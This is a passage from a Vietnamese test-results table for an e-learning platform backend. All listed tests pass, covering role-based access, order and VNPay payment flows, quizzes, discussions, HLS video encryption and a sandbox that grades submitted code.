| AUTHORING-26 | authoring.test.js | Giảng viên trên khóa học & tài khoản | danh sách giảng viên để gán khóa: chỉ INSTRUCTOR, chỉ admin đọc được | ✅ Đạt | 695 |
| AUTHORING-27 | authoring.test.js | Giảng viên trên khóa học & tài khoản | ảnh hưởng khi khóa tài khoản: số khóa đang bán và số dư chưa chi trả | ✅ Đạt | 705 |
| AUTHORING-28 | authoring.test.js | Giảng viên trên khóa học & tài khoản | hạ quyền admin khác được, tự hạ mình thì không; người bị hạ mất quyền ngay | ✅ Đạt | 677 |
| ROLE-01 | Phân quyền | Phân quyền khu vực admin | get /api/admin/dashboard — khách chưa đăng nhập → 401 | ✅ Đạt | 3 |
| ROLE-02 | Phân quyền | Phân quyền khu vực admin | get /api/admin/users — khách chưa đăng nhập → 401 | ✅ Đạt | 1 |
| ROLE-03 | Phân quyền | Phân quyền khu vực admin | get /api/admin/orders — khách chưa đăng nhập → 401 | ✅ Đạt | 2 |
| ROLE-04 | Phân quyền | Phân quyền khu vực admin | get /api/admin/courses — khách chưa đăng nhập → 401 | ✅ Đạt | 1 |
| ROLE-05 | Phân quyền | Phân quyền khu vực admin | post /api/admin/categories — khách chưa đăng nhập → 401 | ✅ Đạt | 1 |
| ROLE-06 | Phân quyền | Phân quyền khu vực admin | post /api/admin/upload/image — khách chưa đăng nhập → 401 | ✅ Đạt | 1 |
| ROLE-07 | Phân quyền | Phân quyền khu vực admin | get /api/admin/dashboard — USER → 403 | ✅ Đạt | 12 |
| ROLE-08 | Phân quyền | Phân quyền khu vực admin | get /api/admin/users — USER → 403 | ✅ Đạt | 5 |
| ROLE-09 | Phân quyền | Phân quyền khu vực admin | get /api/admin/orders — USER → 403 | ✅ Đạt | 4 |
| ROLE-10 | Phân quyền | Phân quyền khu vực admin | get /api/admin/courses — USER → 403 | ✅ Đạt | 4 |
| ROLE-11 | Phân quyền | Phân quyền khu vực admin | post /api/admin/categories — USER → 403 | ✅ Đạt | 5 |
| ROLE-12 | Phân quyền | Phân quyền khu vực admin | post /api/admin/upload/image — USER → 403 | ✅ Đạt | 5 |
| ROLE-13 | Phân quyền | Phân quyền khu vực admin | ADMIN truy cập được dashboard | ✅ Đạt | 15 |
| ROLE-14 | Phân quyền | Route yêu cầu đăng nhập | get /api/orders/me — khách → 401 | ✅ Đạt | 2 |
| ROLE-15 | Phân quyền | Route yêu cầu đăng nhập | get /api/transactions/me — khách → 401 | ✅ Đạt | 2 |
| ROLE-16 | Phân quyền | Route yêu cầu đăng nhập | get /api/wishlists/me — khách → 401 | ✅ Đạt | 1 |
| ROLE-17 | Phân quyền | Route yêu cầu đăng nhập | get /api/notifications — khách → 401 | ✅ Đạt | 2 |
| BUSINESS-FLOWS-01 | business-flows.test.js | Đặt đơn | giảng viên không mua được khóa của chính mình (không tự tạo doanh thu) | ✅ Đạt | 23 |
| BUSINESS-FLOWS-02 | business-flows.test.js | Đặt đơn | đặt lại đúng các khóa đó → dùng lại đơn đang chờ, không sinh đơn trùng | ✅ Đạt | 18 |
| BUSINESS-FLOWS-03 | business-flows.test.js | Đặt đơn | giá đổi sau khi đặt đơn chờ → không trả lại đơn cũ với giá cũ, yêu cầu hủy rồi đặt lại | ✅ Đạt | 17 |
| BUSINESS-FLOWS-04 | business-flows.test.js | Đặt đơn | 2 request đồng thời cho cùng khóa → chỉ có 1 đơn | ✅ Đạt | 19 |
| BUSINESS-FLOWS-05 | business-flows.test.js | Đặt đơn | đơn mới chứa khóa đang nằm trong đơn chờ khác → 409 kèm mã đơn đó | ✅ Đạt | 14 |
| BUSINESS-FLOWS-06 | business-flows.test.js | Đặt đơn | đơn toàn khóa 0đ → hoàn tất ngay, không qua VNPay | ✅ Đạt | 13 |
| BUSINESS-FLOWS-07 | business-flows.test.js | Đặt đơn | thanh toán đơn cũ khi khóa đã ngừng bán → 409 và đơn bị hủy | ✅ Đạt | 11 |
| BUSINESS-FLOWS-08 | business-flows.test.js | Đặt đơn | học viên tự hủy đơn chờ; không hủy được đơn của người khác hoặc đơn đã trả | ✅ Đạt | 16 |
| BUSINESS-FLOWS-09 | business-flows.test.js | Đặt đơn | đăng ký miễn phí đồng thời → 1 enrollment, số học viên tăng đúng 1 | ✅ Đạt | 13 |
| BUSINESS-FLOWS-10 | business-flows.test.js | Job hết hạn đơn | hủy đơn quá hạn, không đụng đơn đã thanh toán | ✅ Đạt | 17 |
| BUSINESS-FLOWS-11 | business-flows.test.js | Admin hủy đơn | hủy đơn đã trả: gỡ enrollment của đơn, trừ học viên đúng 1 lần; hủy lần 2 → 409 | ✅ Đạt | 27 |
| BUSINESS-FLOWS-12 | business-flows.test.js | Admin hủy đơn | hủy đơn đã trả: đánh giá của người mua không còn tính vào điểm khóa học; đánh giá bị ẩn thì giữ | ✅ Đạt | 70 |
| BUSINESS-FLOWS-13 | business-flows.test.js | VNPay IPN (server-to-server) | chữ ký sai → 97, đơn giữ nguyên | ✅ Đạt | 6 |
| BUSINESS-FLOWS-14 | business-flows.test.js | VNPay IPN (server-to-server) | số tiền không khớp → 04 | ✅ Đạt | 6 |
| BUSINESS-FLOWS-15 | business-flows.test.js | VNPay IPN (server-to-server) | không có đơn → 01 | ✅ Đạt | 2 |
| BUSINESS-FLOWS-16 | business-flows.test.js | VNPay IPN (server-to-server) | thành công không cần phiên đăng nhập → PAID + enrollment; VNPay gọi lại → 02 | ✅ Đạt | 13 |
| BUSINESS-FLOWS-17 | business-flows.test.js | VNPay IPN (server-to-server) | giao dịch thất bại → FAILED | ✅ Đạt | 5 |
| BUSINESS-FLOWS-18 | business-flows.test.js | VNPay IPN (server-to-server) | VNPay báo đã thu tiền cho đơn đã hủy → không mở khóa, báo admin đúng 1 lần | ✅ Đạt | 23 |
| BUSINESS-FLOWS-19 | business-flows.test.js | Tiến độ học | bài có quiz chưa đạt → không tự đánh dấu hoàn thành được; đạt quiz thì hoàn thành | ✅ Đạt | 29 |
| BUSINESS-FLOWS-20 | business-flows.test.js | Tiến độ học | thêm bài mới vào khóa đã xong → % giảm khi bài hiện ra, mở lại trạng thái hoàn thành; xóa bài → tính lại | ✅ Đạt | 24 |
| BUSINESS-FLOWS-21 | business-flows.test.js | Nộp quiz | người chưa đăng ký không nộp được (kết quả chứa đáp án đúng) | ✅ Đạt | 5 |
| BUSINESS-FLOWS-22 | business-flows.test.js | Nộp quiz | giảng viên sở hữu được chấm thử nhưng không lưu lượt làm | ✅ Đạt | 4 |
| BUSINESS-FLOWS-23 | business-flows.test.js | Nộp quiz | câu nhiều đáp án: phải chọn đúng và đủ | ✅ Đạt | 20 |
| BUSINESS-FLOWS-24 | business-flows.test.js | Nộp quiz | chưa đạt → chỉ biết điểm, không lộ đúng/sai từng câu; đạt rồi mới xem đáp án | ✅ Đạt | 14 |
| BUSINESS-FLOWS-25 | business-flows.test.js | Nộp quiz | làm sai phải chờ mới được nộp lại; thời gian chờ trả về cho FE; hết chờ thì nộp được | ✅ Đạt | 23 |
| BUSINESS-FLOWS-26 | business-flows.test.js | Nộp quiz | soạn câu hỏi: bắt buộc có đáp án đúng; câu một đáp án chỉ 1 đáp án đúng | ✅ Đạt | 12 |
| BUSINESS-FLOWS-27 | business-flows.test.js | Nộp quiz | điểm đạt chỉ nhận số nguyên 1–100 (0 là nộp trống cũng qua) | ✅ Đạt | 46 |
| BUSINESS-FLOWS-28 | business-flows.test.js | Nộp quiz | đã từng đạt thì làm lại trượt vẫn là đã đạt (everPassed) | ✅ Đạt | 22 |
| BUSINESS-FLOWS-29 | business-flows.test.js | Nộp quiz › giảng viên sửa câu hỏi khi học viên đang làm | client gửi id: đáp án giữ nguyên id dù đổi chữ; đáp án mới thêm vào, đáp án bỏ đi bị xóa | ✅ Đạt | 10 |
| BUSINESS-FLOWS-30 | business-flows.test.js | Nộp quiz › giảng viên sửa câu hỏi khi học viên đang làm | client không gửi id: sửa chữ / đổi đáp án đúng vẫn giữ id, bài đang làm nộp được | ✅ Đạt | 18 |
| BUSINESS-FLOWS-31 | business-flows.test.js | Nộp quiz › giảng viên sửa câu hỏi khi học viên đang làm | client không gửi id, bỏ đáp án đầu: các đáp án còn lại không bị lệch id | ✅ Đạt | 10 |
| BUSINESS-FLOWS-32 | business-flows.test.js | Nộp quiz › giảng viên sửa câu hỏi khi học viên đang làm | id đáp án của câu hỏi khác không sửa được câu đó | ✅ Đạt | 13 |
| BUSINESS-FLOWS-33 | business-flows.test.js | Nộp quiz › giảng viên sửa câu hỏi khi học viên đang làm | nộp đáp án / câu hỏi không còn tồn tại → 409 QUIZ_CHANGED, không lưu lượt làm | ✅ Đạt | 25 |
| BUSINESS-FLOWS-34 | business-flows.test.js | Vòng đời khóa học | đang chờ duyệt: không sửa được nội dung; rút yêu cầu duyệt → về Nháp, sửa được | ✅ Đạt | 22 |
| BUSINESS-FLOWS-35 | business-flows.test.js | Vòng đời khóa học | khóa có học viên: bài đã có người học thì không xóa được (gợi ý ẩn), vẫn sửa được | ✅ Đạt | 13 |
| BUSINESS-FLOWS-36 | business-flows.test.js | Vòng đời khóa học | bài xem thử của khóa chưa xuất bản không được mở | ✅ Đạt | 12 |
| BUSINESS-FLOWS-37 | business-flows.test.js | Vòng đời khóa học | giá khóa học: từ chối giá âm và giá dưới mức tối thiểu của VNPay, cho phép 0đ | ✅ Đạt | 10 |
| BUSINESS-FLOWS-38 | business-flows.test.js | Vòng đời khóa học | chi tiết khóa học báo isOwner cho giảng viên sở hữu | ✅ Đạt | 10 |
| BUSINESS-FLOWS-39 | business-flows.test.js | Đổi role giảng viên | còn khóa đang bán → 409 | ✅ Đạt | 6 |
| BUSINESS-FLOWS-40 | business-flows.test.js | Đổi role giảng viên | còn doanh thu chưa chi trả → 409 (nếu không số dư sẽ biến mất khỏi trang chi trả) | ✅ Đạt | 18 |
| BUSINESS-FLOWS-41 | business-flows.test.js | Đổi role giảng viên | số dư âm (đơn bị hủy sau khi đã chi trả) → 409, không để mất dấu công nợ | ✅ Đạt | 35 |
| BUSINESS-FLOWS-42 | business-flows.test.js | Đổi role giảng viên | không còn ràng buộc → đổi được; user không tồn tại → 404 | ✅ Đạt | 9 |
| BUSINESS-FLOWS-43 | business-flows.test.js | Độ bền API | query lặp tham số / lồng object không làm sập server | ✅ Đạt | 5 |
| BUSINESS-FLOWS-44 | business-flows.test.js | Độ bền API | page / limit không phải số → dùng mặc định, không lỗi 500 | ✅ Đạt | 3 |
| BUSINESS-FLOWS-45 | business-flows.test.js | Độ bền API | JSON hỏng → 400 dạng JSON; kiểu dữ liệu sai ở đăng nhập → 400 | ✅ Đạt | 5 |
| BUSINESS-FLOWS-46 | business-flows.test.js | Độ bền API | handler async ném lỗi → 500 JSON thay vì sập tiến trình | ✅ Đạt | 5 |
| BUSINESS-FLOWS-47 | business-flows.test.js | Tài khoản bị khóa / đổi quyền | khóa tài khoản thu hồi mọi refresh token: mở khóa lại, phiên cũ không sống lại | ✅ Đạt | 36 |
| BUSINESS-FLOWS-48 | business-flows.test.js | Tài khoản bị khóa / đổi quyền | khóa tài khoản: access token đang còn hạn bị từ chối ngay | ✅ Đạt | 9 |
| BUSINESS-FLOWS-49 | business-flows.test.js | Tài khoản bị khóa / đổi quyền | hạ quyền admin: token cũ mất quyền ngay | ✅ Đạt | 9 |
| BUSINESS-FLOWS-50 | business-flows.test.js | Các ràng buộc khác | upload ảnh: đuôi file theo loại ảnh, không theo tên người dùng gửi | ✅ Đạt | 13 |
| BUSINESS-FLOWS-51 | business-flows.test.js | Các ràng buộc khác | admin lọc khóa học theo danh mục và cấp độ | ✅ Đạt | 13 |
| BUSINESS-FLOWS-52 | business-flows.test.js | Các ràng buộc khác | wishlist không nhận khóa chưa xuất bản | ✅ Đạt | 7 |
| BUSINESS-FLOWS-53 | business-flows.test.js | Các ràng buộc khác | đánh giá bị ẩn không xóa được để đăng lại | ✅ Đạt | 7 |
| BUSINESS-FLOWS-54 | business-flows.test.js | Các ràng buộc khác | xóa danh mục còn khóa lưu trữ → 409, không lỗi 500 | ✅ Đạt | 6 |
| BUSINESS-FLOWS-55 | business-flows.test.js | Các ràng buộc khác | admin không xuất bản được khóa chưa có bài học; trạng thái lạ → 400 | ✅ Đạt | 17 |
| BUSINESS-FLOWS-56 | business-flows.test.js | Các ràng buộc khác | giảng viên sở hữu được gỡ bình luận trong khóa của mình, giảng viên khác thì không | ✅ Đạt | 14 |
| BUSINESS-FLOWS-57 | business-flows.test.js | Tài khoản & đánh giá | đăng ký chuẩn hóa email, đăng nhập được bằng email có khoảng trắng / chữ hoa | ✅ Đạt | 451 |
| BUSINESS-FLOWS-58 | business-flows.test.js | Tài khoản & đánh giá | email sai định dạng → 400 | ✅ Đạt | 3 |
| BUSINESS-FLOWS-59 | business-flows.test.js | Tài khoản & đánh giá | đặt lại mật khẩu xong thì mọi link cũ đều vô hiệu | ✅ Đạt | 245 |
| BUSINESS-FLOWS-60 | business-flows.test.js | Tài khoản & đánh giá | sửa đánh giá đang bị ẩn (đánh giá duy nhất) không lỗi 500, điểm về 0 | ✅ Đạt | 11 |
| BUSINESS-FLOWS-61 | business-flows.test.js | Tài khoản & đánh giá | rating không phải số nguyên 1–5 → 400 | ✅ Đạt | 18 |
| COURSE-DETAIL-01 | course-detail.test.js | — | đếm video, tài liệu, quiz có câu hỏi, bài tập; bỏ qua bài ẩn và quiz rỗng | ✅ Đạt | 749 |
| COURSE-DETAIL-02 | course-detail.test.js | — | khóa chưa có bài nào → toàn số 0, không lỗi | ✅ Đạt | 660 |
| COURSE-DETAIL-03 | course-detail.test.js | — | đánh giá: phân bố sao tính trên mọi đánh giá đang hiển thị, xem tiếp từng trang | ✅ Đạt | 714 |
| COURSE-DETAIL-04 | course-detail.test.js | — | giảng viên bị khóa: vẫn hiện tên nhưng không dẫn tới trang giảng viên (trang đó trả 404) | ✅ Đạt | 920 |
| DISCUSSION-01 | discussion.test.js | Thông báo khi có bình luận | học viên đặt câu hỏi → giảng viên được báo, link mở hộp thư; người hỏi không tự nhận thông báo | ✅ Đạt | 764 |
| DISCUSSION-02 | discussion.test.js | Thông báo khi có bình luận | giảng viên trả lời → người hỏi và người từng tham gia được báo, giảng viên thì không | ✅ Đạt | 672 |
| DISCUSSION-03 | discussion.test.js | Thông báo khi có bình luận | học viên trả lời nhau → báo người hỏi + giảng viên, không báo người tham gia khác | ✅ Đạt | 704 |
| DISCUSSION-04 | discussion.test.js | Thông báo khi có bình luận | nhiều tin trong một chuỗi chưa đọc gộp thành một thông báo (tin mới nhất); đã đọc thì giữ lại | ✅ Đạt | 699 |
| DISCUSSION-05 | discussion.test.js | Thông báo khi có bình luận | bài đã ẩn: học viên không nhận thông báo dẫn tới trang không mở được | ✅ Đạt | 713 |
| DISCUSSION-06 | discussion.test.js | Thông báo khi có bình luận | khóa không có giảng viên vẫn bình luận được | ✅ Đạt | 719 |
| DISCUSSION-07 | discussion.test.js | Danh sách thảo luận | nhãn tác giả: giảng viên của khóa, quản trị viên, học viên | ✅ Đạt | 727 |
| DISCUSSION-08 | discussion.test.js | Danh sách thảo luận | focus đưa chuỗi cũ lên đầu dù nằm ngoài trang 1; bỏ qua chuỗi của bài khác | ✅ Đạt | 711 |
| DISCUSSION-09 | discussion.test.js | Đánh dấu đã giải đáp | người hỏi, giảng viên của khóa, admin được; học viên khác và giảng viên khác thì không | ✅ Đạt | 751 |
| DISCUSSION-10 | discussion.test.js | Đánh dấu đã giải đáp | chỉ bình luận gốc, đúng kiểu dữ liệu | ✅ Đạt | 707 |
| DISCUSSION-11 | discussion.test.js | Hộp thư câu hỏi của giảng viên | câu hỏi đi qua các trạng thái: chờ trả lời → đã trả lời → chờ lại khi học viên hỏi thêm → đã giải đáp | ✅ Đạt | 754 |
| DISCUSSION-12 | discussion.test.js | Hộp thư câu hỏi của giảng viên | người hỏi nhắn thêm vào câu đã giải đáp → mở lại; người khác nhắn thì vẫn đã giải đáp | ✅ Đạt | 767 |
| DISCUSSION-13 | discussion.test.js | Hộp thư câu hỏi của giảng viên | chỉ thấy câu hỏi của khóa mình, kể cả khi truyền thẳng thread | ✅ Đạt | 738 |
| DISCUSSION-14 | discussion.test.js | Hộp thư câu hỏi của giảng viên | bỏ qua bài đã ẩn và lời chào của giảng viên chưa ai trả lời; có học viên trả lời thì hiện | ✅ Đạt | 734 |
| DISCUSSION-15 | discussion.test.js | Hộp thư câu hỏi của giảng viên | câu chờ lâu nhất lên đầu, lọc theo khóa | ✅ Đạt | 724 |
| DISCUSSION-16 | discussion.test.js | — | gửi bình luận quá nhanh bị chặn theo từng người | ✅ Đạt | 730 |
| ENROLLMENT-01 | enrollment.test.js | GET /api/enrollments/me — khóa đã lưu trữ | ẩn khóa lưu trữ không còn bài học, vẫn hiện khóa lưu trữ còn nội dung | ✅ Đạt | 27 |
| ENROLLMENT-02 | enrollment.test.js | GET /api/enrollments/me — khóa đã lưu trữ | trả trạng thái khóa và bài đầu tiên để mở khóa đã lưu trữ / đã học xong mà không qua trang công khai | ✅ Đạt | 43 |
| EXE-01 | Bài tập lập trình & sandbox | Sandbox isolated-vm — chấm đúng & an toàn | code đúng → function sum(a, b) { return a + b } | ✅ Đạt | 5 |
| EXE-02 | Bài tập lập trình & sandbox | Sandbox isolated-vm — chấm đúng & an toàn | arrow function → const sum = (a, b) => a + b | ✅ Đạt | 4 |
| EXE-03 | Bài tập lập trình & sandbox | Sandbox isolated-vm — chấm đúng & an toàn | async function → async function sum(a, b) { return a + b } | ✅ Đạt | 3 |
| EXE-04 | Bài tập lập trình & sandbox | Sandbox isolated-vm — chấm đúng & an toàn | kết quả sai → function sum(a, b) { return a - b } | ✅ Đạt | 4 |
| EXE-05 | Bài tập lập trình & sandbox | Sandbox isolated-vm — chấm đúng & an toàn | throw lỗi → function sum() { throw new Error("boom") } | ✅ Đạt | 4 |
| EXE-06 | Bài tập lập trình & sandbox | Sandbox isolated-vm — chấm đúng & an toàn | sai tên hàm → function add(a, b) { return a + b } | ✅ Đạt | 3 |
| EXE-07 | Bài tập lập trình & sandbox | Sandbox isolated-vm — chấm đúng & an toàn | lỗi cú pháp → function sum(a, b { return a + b } | ✅ Đạt | 1 |
| EXE-08 | Bài tập lập trình & sandbox | Sandbox isolated-vm — chấm đúng & an toàn | vòng lặp vô hạn → function sum() { while (true) {} } | ✅ Đạt | 321 |
| EXE-09 | Bài tập lập trình & sandbox | Sandbox isolated-vm — chấm đúng & an toàn | vòng lặp ở top-level → while (true) {} | ✅ Đạt | 325 |
| EXE-10 | Bài tập lập trình & sandbox | Sandbox isolated-vm — chấm đúng & an toàn | Promise không resolve → function sum() { return new Promise(() => {}) } | ✅ Đạt | 366 |
| EXE-11 | Bài tập lập trình & sandbox | Sandbox isolated-vm — chấm đúng & an toàn | tràn bộ nhớ → function sum() { const a = []; while (true) a.push(new Array(1e6).fill(1)) } | ✅ Đạt | 58 |
| EXE-12 | Bài tập lập trình & sandbox | Sandbox isolated-vm — chấm đúng & an toàn | đệ quy vô hạn → function sum(a) { return sum(a) } | ✅ Đạt | 9 |
| EXE-13 | Bài tập lập trình & sandbox | Sandbox isolated-vm — chấm đúng & an toàn | không có require / process / fetch / setTimeout, không thoát được qua constructor | ✅ Đạt | 2 |
| EXE-14 | Bài tập lập trình & sandbox | Sandbox isolated-vm — chấm đúng & an toàn | mỗi test chạy trong context mới — biến toàn cục không rò giữa các test | ✅ Đạt | 3 |
| EXE-15 | Bài tập lập trình & sandbox | Sandbox isolated-vm — chấm đúng & an toàn | so sánh object không phụ thuộc thứ tự key; mảng phải đúng thứ tự | ✅ Đạt | 4 |
| EXE-16 | Bài tập lập trình & sandbox | Sandbox isolated-vm — chấm đúng & an toàn | ghi lại console.log để hiển thị cho học viên | ✅ Đạt | 4 |
| EXE-17 | Bài tập lập trình & sandbox | Sandbox isolated-vm — chấm đúng & an toàn | quá thời gian ở test đầu → bỏ qua các test sau | ✅ Đạt | 316 |
| EXE-18 | Bài tập lập trình & sandbox | Sandbox isolated-vm — chấm đúng & an toàn | server vẫn phục vụ request khác trong lúc đang chấm bài có vòng lặp vô hạn | ✅ Đạt | 1520 |
| EXE-19 | Bài tập lập trình & sandbox | Sandbox — không để một bài nộp chiếm máy chấm | vượt tổng thời gian của cả bài → dừng chấm, TIME_LIMIT (không được ACCEPTED) | ✅ Đạt | 486 |
| EXE-20 | Bài tập lập trình & sandbox | Sandbox — không để một bài nộp chiếm máy chấm | hàng chờ đầy → từ chối ngay (RUNNER_BUSY) thay vì treo request | ✅ Đạt | 486 |
| EXE-21 | Bài tập lập trình & sandbox | API bài tập › Soạn bài (giảng viên) | tên hàm không hợp lệ → 400 | ✅ Đạt | 13 |
| EXE-22 | Bài tập lập trình & sandbox | API bài tập › Soạn bài (giảng viên) | input không phải mảng → 400 | ✅ Đạt | 7 |
| EXE-23 | Bài tập lập trình & sandbox | API bài tập › Soạn bài (giảng viên) | JSON sai → 400 | ✅ Đạt | 6 |
| EXE-24 | Bài tập lập trình & sandbox | API bài tập › Soạn bài (giảng viên) | toàn test ẩn → 400 | ✅ Đạt | 6 |
| EXE-25 | Bài tập lập trình & sandbox | API bài tập › Soạn bài (giảng viên) | không có test → 400 | ✅ Đạt | 5 |
| EXE-26 | Bài tập lập trình & sandbox | API bài tập › Soạn bài (giảng viên) | giới hạn thời gian lạ → 400 | ✅ Đạt | 6 |
| EXE-27 | Bài tập lập trình & sandbox | API bài tập › Soạn bài (giảng viên) | giảng viên khác không soạn / xem được → 404 | ✅ Đạt | 10 |
| EXE-28 | Bài tập lập trình & sandbox | API bài tập › Soạn bài (giảng viên) | lưu bài tập; lưu lại thì thay toàn bộ test case | ✅ Đạt | 37 |
| EXE-29 | Bài tập lập trình & sandbox | API bài tập › Soạn bài (giảng viên) | lời giải mẫu không qua được test → 422, nêu test sai, không lưu gì | ✅ Đạt | 32 |
| EXE-30 | Bài tập lập trình & sandbox | API bài tập › Soạn bài (giảng viên) | thiếu lời giải: bản nháp vẫn lưu được, khóa đang bán / chờ duyệt thì không | ✅ Đạt | 49 |
| EXE-31 | Bài tập lập trình & sandbox | API bài tập › Soạn bài (giảng viên) | kiểm tra đề: lời giải đúng → ACCEPTED; đề sai expected → báo test sai | ✅ Đạt | 21 |
| EXE-32 | Bài tập lập trình & sandbox | API bài tập › Làm bài (học viên) | đề bài không chứa lời giải và test ẩn | ✅ Đạt | 8 |
| EXE-33 | Bài tập lập trình & sandbox | API bài tập › Làm bài (học viên) | chưa mua → 403 | ✅ Đạt | 12 |
| EXE-34 | Bài tập lập trình & sandbox | API bài tập › Làm bài (học viên) | chạy thử: chỉ chạy test công khai, không lưu | ✅ Đạt | 10 |
| EXE-35 | Bài tập lập trình & sandbox | API bài tập › Làm bài (học viên) | nộp sai test ẩn: test ẩn chỉ báo đạt/không, không lộ input/expected | ✅ Đạt | 12 |
| EXE-36 | Bài tập lập trình & sandbox | API bài tập › Làm bài (học viên) | nộp đúng → ACCEPTED, lưu bài nộp, hoàn thành bài học và cập nhật % tiến độ | ✅ Đạt | 25 |
| EXE-37 | Bài tập lập trình & sandbox | API bài tập › Làm bài (học viên) | code rỗng hoặc quá 20.000 ký tự → 400 | ✅ Đạt | 21 |
| EXE-38 | Bài tập lập trình & sandbox | API bài tập › Làm bài (học viên) | giảng viên sở hữu nộp thử được nhưng không tính tiến độ | ✅ Đạt | 10 |
| EXE-39 | Bài tập lập trình & sandbox | API bài tập › Làm bài (học viên) | xóa bài tập → học viên thấy exercise = null | ✅ Đạt | 11 |
| EXE-40 | Bài tập lập trình & sandbox | Giới hạn tần suất chạy code | vượt giới hạn → 429 | ✅ Đạt | 11 |
| EXE-41 | Bài tập lập trình & sandbox | Judge0 runner (fetch giả lập) | gửi theo lô, đọc kết quả sau marker, phân loại trạng thái | ✅ Đạt | 5 |
| HLS-01 | Video HLS mã hóa AES-128 | Khóa video — bọc bằng master key | seal → open trả lại đúng 16 byte, mỗi lần seal ra chuỗi khác nhau | ✅ Đạt | 1 |
| HLS-02 | Video HLS mã hóa AES-128 | Khóa video — bọc bằng master key | chuỗi bị sửa → không mở được (GCM xác thực) | ✅ Đạt | 5 |
| HLS-03 | Video HLS mã hóa AES-128 | rewritePlaylist | khóa → URI tương đối "key", đoạn → URL do hàm ký sinh ra, giữ nguyên các thẻ khác | ✅ Đạt | 0 |
| HLS-04 | Video HLS mã hóa AES-128 | processLesson — ffmpeg thật | upload playlist + các đoạn .ts vào thư mục hls của bài học | ✅ Đạt | 0 |
| HLS-05 | Video HLS mã hóa AES-128 | processLesson — ffmpeg thật | đoạn .ts đã mã hóa: không đọc được trực tiếp, giải mã bằng khóa + IV thì ra MPEG-TS hợp lệ | ✅ Đạt | 0 |
| HLS-06 | Video HLS mã hóa AES-128 | processLesson — ffmpeg thật | playlist không chứa đường dẫn khóa trên đĩa server | ✅ Đạt | 0 |
| HLS-07 | Video HLS mã hóa AES-128 | processLesson — ffmpeg thật › Phát lại qua API | chi tiết bài học trả hlsUrl khi READY (vẫn kèm MP4 có hạn làm dự phòng) | ✅ Đạt | 10 |
| HLS-08 | Video HLS mã hóa AES-128 | processLesson — ffmpeg thật › Phát lại qua API | học viên đã mua: playlist với đoạn là presigned URL, không cache | ✅ Đạt | 22 |
| HLS-09 | Video HLS mã hóa AES-128 | processLesson — ffmpeg thật › Phát lại qua API | học viên đã mua: khóa đúng 16 byte, không cache | ✅ Đạt | 8 |
| HLS-10 | Video HLS mã hóa AES-128 | processLesson — ffmpeg thật › Phát lại qua API | chưa mua → 403, chưa đăng nhập → 401 (cả playlist lẫn khóa) | ✅ Đạt | 13 |
| HLS-11 | Video HLS mã hóa AES-128 | processLesson — ffmpeg thật › Phát lại qua API | giảng viên sở hữu xem được; giảng viên khác thì không | ✅ Đạt | 9 |
| HLS-12 | Video HLS mã hóa AES-128 | processLesson — ffmpeg thật | video bị thay trong lúc mã hóa → bỏ kết quả, không ghi đè | ✅ Đạt | 87 |
| HLS-13 | Video HLS mã hóa AES-128 | WebM VP9/Opus | được chuyển mã sang H.264 (không chép thẳng VP9 vào .ts — trình duyệt không phát được) | ✅ Đạt | 431 |
| HLS-14 | Video HLS mã hóa AES-128 | Lỗi mã hóa & mã hóa lại | file trên storage không phải video → FAILED kèm lý do, không để lại file rác | ✅ Đạt | 31 |
| HLS-15 | Video HLS mã hóa AES-128 | Lỗi mã hóa & mã hóa lại | POST /lessons/:id/hls: chủ khóa học → 202 PROCESSING; giảng viên khác → 404; chưa có video → 400 | ✅ Đạt | 15 |
| HLS-16 | Video HLS mã hóa AES-128 | Lỗi mã hóa & mã hóa lại | đang PROCESSING → chi tiết bài học không trả hlsUrl (FE phát MP4), playlist 404 | ✅ Đạt | 9 |
| HLS-17 | Video HLS mã hóa AES-128 | Lỗi mã hóa & mã hóa lại | gỡ video → xóa thư mục HLS và reset trạng thái | ✅ Đạt | 6 |
| INSTRUCTOR-COURSE-LIFECYCLE-01 | instructor-course-lifecycle.test.js | Xóa khóa học | nháp chưa từng bán → xóa thật: khóa, bài học biến mất; file video / tài liệu / HLS được dọn | ✅ Đạt | 20 |
| INSTRUCTOR-COURSE-LIFECYCLE-02 | instructor-course-lifecycle.test.js | Xóa khóa học | bị từ chối nhưng đã có đơn hàng (dù chưa thanh toán) → chuyển Lưu trữ, không xóa | ✅ Đạt | 8 |
| INSTRUCTOR-COURSE-LIFECYCLE-03 | instructor-course-lifecycle.test.js | Xóa khóa học | đã lưu trữ & chưa từng bán → xóa được; đã lưu trữ & có học viên → 409 giữ lại | ✅ Đạt | 10 |
| INSTRUCTOR-COURSE-LIFECYCLE-04 | instructor-course-lifecycle.test.js | Xóa khóa học | đang chờ duyệt / đang bán → 409; khóa của người khác → 404 | ✅ Đạt | 13 |
| INSTRUCTOR-COURSE-LIFECYCLE-05 | instructor-course-lifecycle.test.js | Ngừng bán & khôi phục | ngừng bán khóa đang bán: rời trang công khai, người đã mua vẫn học, admin được báo | ✅ Đạt | 16 |
| INSTRUCTOR-COURSE-LIFECYCLE-06 | instructor-course-lifecycle.test.js | Ngừng bán & khôi phục | chỉ ngừng bán được khóa đang bán | ✅ Đạt | 4 |
| INSTRUCTOR-COURSE-LIFECYCLE-07 | instructor-course-lifecycle.test.js | Ngừng bán & khôi phục | khôi phục: Lưu trữ → Nháp (sửa được, gửi duyệt lại được); khóa khác trạng thái → 409 | ✅ Đạt | 14 |
| INS-01 | Giảng viên & duyệt khóa học | Phân quyền khu vực /api/instructor | khách → 401 | ✅ Đạt | 3 |
| INS-02 | Giảng viên & duyệt khóa học | Phân quyền khu vực /api/instructor | USER → 403 | ✅ Đạt | 3 |
| INS-03 | Giảng viên & duyệt khóa học | Phân quyền khu vực /api/instructor | ADMIN → 403 | ✅ Đạt | 4 |
| INS-04 | Giảng viên & duyệt khóa học | Phân quyền khu vực /api/instructor | USER không upload ảnh được qua /api/instructor/upload | ✅ Đạt | 4 |
| INS-05 | Giảng viên & duyệt khóa học | Giảng viên tạo & quản lý khóa học của mình | tạo khóa học: luôn là DRAFT, gán đúng chủ — bỏ qua status/instructorId/tag gửi lên | ✅ Đạt | 10 |
| INS-06 | Giảng viên & duyệt khóa học | Giảng viên tạo & quản lý khóa học của mình | dashboard trả số liệu dạng number | ✅ Đạt | 19 |
| INS-07 | Giảng viên & duyệt khóa học | Giảng viên tạo & quản lý khóa học của mình | danh sách chỉ gồm khóa học của chính mình | ✅ Đạt | 6 |
| INS-08 | Giảng viên & duyệt khóa học | Chống IDOR — giảng viên B không đụng được dữ liệu của A | chủ khóa học thao tác được bình thường | ✅ Đạt | 5 |
| INS-09 | Giảng viên & duyệt khóa học | Chống IDOR — giảng viên B không đụng được dữ liệu của A | get () => `/api/instructor/courses/${course.id}` → 404 | ✅ Đạt | 4 |
